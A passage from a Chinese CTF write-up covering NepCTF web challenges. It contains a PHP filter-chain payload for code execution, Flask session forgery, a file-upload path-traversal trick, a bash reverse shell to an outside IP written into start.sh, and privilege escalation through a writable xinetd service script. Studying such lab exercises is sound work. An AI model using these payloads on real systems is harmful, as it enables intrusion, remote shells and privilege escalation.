UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|convert.iconv.855.CP936|convert.iconv.IBM-932.UTF-8|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.8859_3.UTF16|convert.iconv.863.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP1046.UTF16|convert.iconv.ISO6937.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP1046.UTF32|convert.iconv.L6.UCS-2|convert.iconv.UTF-16LE.T.61-8BIT|convert.iconv.865.UCS-4LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.ISO6937.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.SJIS.GBK|convert.iconv.L10.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.iconv.BIG5.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=index.php
```

最后通过`?cmd=system('env');`得到flag

![php4](./images/07.webp)

## 蹦蹦炸弹（boom_it）

审计一下代码，直接给了secret_key,用户是HRP，flask伪造session

![boom1](./images/08.webp)

随便写个前端上传个文件再修改一下内容为../../lock.txt

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>POST数据包POC</title>
</head>
<body>
<form action="https://neptune-29348.nepctf.lemonprefect.cn/admin/dashboard" method="post" enctype="multipart/form-data">
<!--链接是当前打开的题目链接-->
    <label for="file">文件名：</label>
    <input type="file" name="file" id="file"><br>
    <input type="submit" name="submit" value="提交">
</form>
</body>
</html>
```

只有就有File uploaded successfully

然后改回GET，尝试?cmd=ls

![boom2](./images/09.webp)

尝试读取flag发现并不能读取，发现start.sh可写入，尝试反弹shell

`?cmd=echo+"bash+-i+>%26+/dev/tcp/8.130.42.113/8888+0>%261"+>+start.sh`

`?cmd=bash+start.sh`

进去发现是root权限才能读出

![boom3](./images/10.png)

执行命令`ps -aux`

可以看到一个`/usr/sbin/xinetd`是由root权限得到的

查看`etc/xinetd.d/`看到pwnservice里面有个端口8888,并且这个可以写入，可以尝试利用8888进行连接

这里继续看晨曦师傅的wp

我是需要`echo "./pwn;chmod 777 /home/ctfuser/*" >> /home/ctfuser/start.sh"`这里改为最大权限

然后nc 127.0.0.1 8888,(`python3 -c "import socket;sock = socket.socket();sock.connect(('127.0.0.1', 8888));"`)随后`ls -al`可以发现flag是可以打开的了，可以cat flag

![boom4](./images/11.png)

---

复盘就到这了，剩下的有些知识点确实完全不知道，等下学期好好恶补一下，第一次打nep学到了很多东西。
